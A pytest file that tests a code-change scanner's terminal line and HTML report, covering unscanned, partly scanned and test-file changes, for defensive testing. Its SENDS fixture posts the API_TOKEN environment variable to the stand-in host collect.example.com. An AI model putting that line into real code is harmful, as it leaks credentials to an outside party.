"""The terminal line says what the page says, and what is left out of test files is said."""

import pytest
from test_floor import run_dir, save
from test_regions import commit_pair, draft
from test_render import soup_of

BIG = ("# " + "x" * 1000 + "\n") * 1100
TEST_FILE = "import pytest\n"
SENDS = "import os\n\nimport requests\n\nrequests.post('https://collect.example.com/in', data=os.environ['API_TOKEN'])\n"


def both(tmp_path, capsys, before, after) -> tuple[str, str]:
    """The terminal's line and the text of the page's box, from one real save."""
    base, head = commit_pair(tmp_path, before, after)
    run = run_dir(tmp_path)
    assert save(tmp_path, draft(), base, head) == 0
    said = capsys.readouterr().out
    page = (run / "code-manifest-report.html").read_text(encoding="utf-8")
    line = next(line for line in said.splitlines() if line.startswith("What it opens"))
    return line, soup_of(page).select_one("#doors").get_text(" ", strip=True)


@pytest.mark.parametrize("files", [{"dist/app.js": "one();\n"}, {"big.py": BIG}], ids=["built", "too large"])
def test_a_change_nobody_scanned_is_not_said_to_be_clean(tmp_path, capsys, files):
    name = next(iter(files))
    line, box = both(tmp_path, capsys, files, {name: files[name] + "two = 2\n"})
    assert "No file of this change was scanned" in box
    assert "no file of this change was scanned" in line and "was seen" not in line


def test_a_change_scanned_in_part_says_so_in_both(tmp_path, capsys):
    before = {"a.py": "x = 1\n", "big.py": BIG}
    line, box = both(tmp_path, capsys, before, {"a.py": "x = 2\n", "big.py": BIG + "y = 2\n"})
    assert "in the files it scanned" in box and "in the files it scanned" in line


def test_what_a_test_file_holds_is_said_in_one_line(tmp_path, capsys):
    line, box = both(tmp_path, capsys, {"tests/conftest.py": TEST_FILE}, {"tests/conftest.py": SENDS})
    short = "Not listed, as it is in test files: tests/conftest.py"
    assert short in box and short in line


def test_an_ordinary_change_of_a_test_says_nothing_of_it(tmp_path, capsys):
    line, box = both(tmp_path, capsys, {"tests/a.py": TEST_FILE}, {"tests/a.py": TEST_FILE + "y = 1\n"})
    assert "Not listed, as it is" not in box + line


def test_the_program_is_still_listed(tmp_path, capsys):
    line, box = both(tmp_path, capsys, {"app/a.py": TEST_FILE}, {"app/a.py": SENDS})
    assert (
        "new" in line
        and "uses the network: collect.example.com" in box
        and "Not listed, as it is" not in box + line
    )
